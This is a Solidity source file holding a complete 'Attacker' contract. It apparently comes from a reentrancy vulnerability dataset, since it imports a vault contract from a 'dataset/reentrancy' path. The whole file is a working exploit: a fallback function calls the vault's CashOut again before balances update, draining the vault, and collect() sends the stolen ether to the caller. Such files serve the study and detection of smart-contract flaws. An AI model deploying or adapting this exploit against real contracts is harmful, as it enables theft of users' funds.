pragma solidity ^0.4.24;
import "../dataset/reentrancy/0x8c7777c45481dba411450c228cb692ac3d550344.sol";

contract Attacker {
    ETH_VAULT public vault;
    uint public amount;

    function Attacker(address _vault) public {
        vault = ETH_VAULT(_vault);
    }

    function attack() public payable {
        amount = msg.value;
        vault.Deposit.value(msg.value)();
        vault.CashOut(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (address(vault).balance >= amount) {
            vault.CashOut(amount);
        }
    }
}
